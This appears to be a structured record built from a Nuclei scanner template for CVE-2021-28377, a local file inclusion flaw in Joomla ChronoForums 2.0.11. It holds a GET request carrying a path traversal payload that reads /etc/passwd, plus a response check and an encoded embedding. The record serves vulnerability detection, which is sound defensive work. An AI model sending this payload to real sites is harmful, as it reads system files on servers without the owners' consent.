# Slot: 0bf7c14eb9de3b5e
## Domain
security/nuclei/medium

## Invariant
Joomla! ChronoForums 2.0.11 - Local File Inclusion

## Context
tags: cve2021, cve, chronoforums, lfi, joomla, chronoengine, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2021/CVE-2021-28377.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php/component/chronoforums2/profiles/avatar/u1?tvout=file&av=../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
6OkCBR3n8fv/6BAF/gQN/vIN//4F/hH/7wYM8APKEPfy+QMC9fQDDgD89gDp/f36BQkB8PwH9QQXFPkPCBfBDv8KBPDwD/H5Dx8PAPnw+vb2CPACEBYEGgL1AeIfBOcHEBH3f+sC//0WEPT5Ev0LAAjnBu4Q//sIFfYg/RcM/Q4WGvINA/7+B/MDFPP47vT5/BLuEPP3+RXoFfj6BgH9CvXmAjXz3PgYCfj+AQv/BwQBGQQPBAPyHPnv+/r9BuH5+PAK9PYMEukaDAEZ6gb07gT7+AcPBdYU7AoV+/b84ZoF+Pjv8gD/9v4MDePi9wQZ/fYHBfvoBwMGMgb/4BEZAef/5vkLEQr9CwztCPsGAQ7v9QH9GQzt/Pf+CRD6AvwWAvz8GvQBF/n7AQryAAsDC/sOBOsIAfgP/fv6+/cZ+qf9IAX6///24wH7G/799BILBRfy+xE9CO8JBQP9C/AVHggC/AECBO/4C+z8BOP8+Q/oA/r7CgkODuf79hAB/Avn

## Metadata
- source: marked
- severity: medium
